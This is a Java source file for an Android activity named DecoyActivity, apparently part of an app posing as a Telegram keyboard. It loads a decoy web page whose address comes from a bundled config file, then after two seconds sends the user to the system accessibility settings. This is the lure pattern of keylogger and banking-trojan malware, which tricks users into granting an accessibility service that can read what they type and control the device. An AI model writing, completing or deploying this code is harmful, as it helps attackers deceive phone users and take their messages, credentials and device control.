package com.telegramkb;
import android.app.Activity;
import android.os.Bundle;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.content.Intent;
import android.provider.Settings;
import android.content.res.AssetManager;
import java.io.InputStreamReader;
import java.io.BufferedReader;

public class DecoyActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_decoy);
        String url = "https://example.com";
        try {
            AssetManager am = getAssets();
            BufferedReader r = new BufferedReader(new InputStreamReader(am.open("config.txt")));
            String line;
            while ((line = r.readLine()) != null) {
                if (line.startsWith("DECOY_URL=")) {
                    url = line.split("=")[1].trim();
                    break;
                }
            }
            r.close();
        } catch (Exception ignored) {}
        // FIX: Cast to WebView
        WebView web = (WebView) findViewById(R.id.webView);
        web.setWebViewClient(new WebViewClient());
        web.getSettings().setJavaScriptEnabled(true);
        web.loadUrl(url);
        new android.os.Handler().postDelayed(() -> {
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        }, 2000);
    }
}
